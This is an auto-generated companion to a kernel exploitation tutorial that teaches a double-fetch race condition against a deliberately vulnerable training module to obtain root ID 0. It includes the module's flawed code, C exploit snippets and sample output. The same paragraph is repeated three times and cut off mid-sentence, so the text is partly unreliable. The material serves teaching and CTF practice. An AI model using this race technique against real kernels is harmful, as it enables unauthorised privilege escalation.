# Double-Fetch without Sleep

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-B81CF7483A4848FD`
> Repository: ir0nstone/cybersec-notes
> Original path: binexp/kernel/double-fetch/double-fetch-without-sleep.md
> Source: https://github.com/ir0nstone/cybersec-notes/blob/9606cbb4d8cbef2cc7f33cc85e3391d218e576fa/binexp/kernel/double-fetch/double-fetch-without-sleep.md
> License: GPL
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

In reality, there won't be a 1-second sleep for your race condition to occur. This means we instead have to hope that it occurs in the assembly instructions between the two dereferences! This will not work every time - in fact, it's quite likely to not work! - so we will instead have two loops; one that keeps writing 0 to the ID, and another that writes another value - e.g. 900 - and then calling write. The aim is for the thread that switches to 0 to sync up so perfectly that the switch occurs inbetween the ID check and the ID "assignment". {% file src="../../../.gitbook/assets/double_fetch_no_sleep.zip" %}

## Concept

If we check the source, we can see that there is no msleep any longer:

## Objective

Reproduce the documented solution for Double-Fetch without Sleep and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Analysis
- Exploitation
- Exploitation (command 2)
- Exploitation (command 3)

## Tools

file

## Phases

### analysis: Analysis

If we check the source, we can see that there is no msleep any longer:

```c
if (creds->id == 0) {
    printk(KERN_ALERT "[Double-Fetch] Attempted to log in as root!");
    return -1;
}

printk("[Double-Fetch] Attempting login...");

if (!strcmp(creds->password, PASSWORD)) {
    id = creds->id;
    printk(KERN_INFO "[Double-Fetch] Password correct! ID set to %d", id);
    return id;
}
```

### exploitation: Exploitation

Our exploit is going to look slightly different! We'll create the Credentials struct again and set the ID to 900: Then we are going to write this struct to the module repeatedly. We will loop it 1,000,000 times (effectively infinite) to make sure it terminates: If the ID returned is 0, we won the race! It is really important to keep in mind exactly what the "success" condition is, and how you can check for it. Now, in the second thread, we will constantly cycle between ID 900 and 0. We do this i

```c
Credentials creds;
creds.id = 900;
strcpy(creds.password, "p4ssw0rd");
```

**Expected:** ~ $ ./exploit 
FD: 3
[    2.140099] [Double-Fetch] Attempted to log in as root!
[    2.140099] [Double-Fetch] Attempted to log in as root!
[+] ID is 0!
[-] Finished race

### exploitation: Exploitation (command 2)

Our exploit is going to look slightly different! We'll create the Credentials struct again and set the ID to 900: Then we are going to write this struct to the module repeatedly. We will loop it 1,000,000 times (effectively infinite) to make sure it terminates: If the ID returned is 0, we won the race! It is really important to keep in mind exactly what the "success" condition is, and how you can check for it. Now, in the second thread, we will constantly cycle between ID 900 and 0. We do this i

```c
// don't want to make the loop infinite, just in case
for (int i = 0; i < 1000000; i++) {
    // now we write the cred struct to the module
    res_id = write(fd, &creds, 0);

    // if res_id is 0, stop the race
    if (!res_id) {
        puts("[+] ID is 0!");
        break;
    }
}
```

**Expected:** ~ $ ./exploit 
FD: 3
[    2.140099] [Double-Fetch] Attempted to log in as root!
[    2.140099] [Double-Fetch] Attempted to log in as root!
[+] ID is 0!
[-] Finished race

### exploitation: Exploitation (command 3)

Our exploit is going to look slightly different! We'll create the Credentials struct again and set the ID to 900: Then we are going to write this struct to the module repeatedly. We will loop it 1,000,000 times (effectively infinite) to make sure it terminates: If the ID returned is 0, we won the race! It is really important to keep in mind exactly what the "success" condition is, and how you can check for it. Now, in the second thread, we will constantly cycle between ID 900 and 0. We do this i

```c
void *switcher(void *arg) {
    volatile Credentials *creds = (volatile Credentials *)arg;

    while (1) {
        creds->id = 0;
        creds->id = 900;
    }
}
```

**Expected:** ~ $ ./exploit 
FD: 3
[    2.140099] [Double-Fetch] Attempted to log in as root!
[    2.140099] [Double-Fetch] Attempted to log in as root!
[+] ID is 0!
[-] Finished race

### analysis: Race Analysis

You might be wondering how tight the race window can be for exploitation - well, gnote from TokyoWesterns CTF 2019 had a race of two assembly instructions: The dereferences [rbx] have just one assembly instruction between, yet we are capable of racing. THAT is just how tight!

Documented artifact:
; note that rbx is the buf argument, user-controlled
cmp dword ptr [rbx], 5
ja default_case
mov eax, [rbx]
mov rax, jump_table[rax*8]
jmp rax

## Source

- Repository: `ir0nstone/cybersec-notes`
- Path: `binexp/kernel/double-fetch/double-fetch-without-sleep.md`
- Commit: `9606cbb4d8cbef2cc7f33cc85e3391d218e576fa`
- URL: https://github.com/ir0nstone/cybersec-notes/blob/9606cbb4d8cbef2cc7f33cc85e3391d218e576fa/binexp/kernel/double-fetch/double-fetch-without-sleep.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
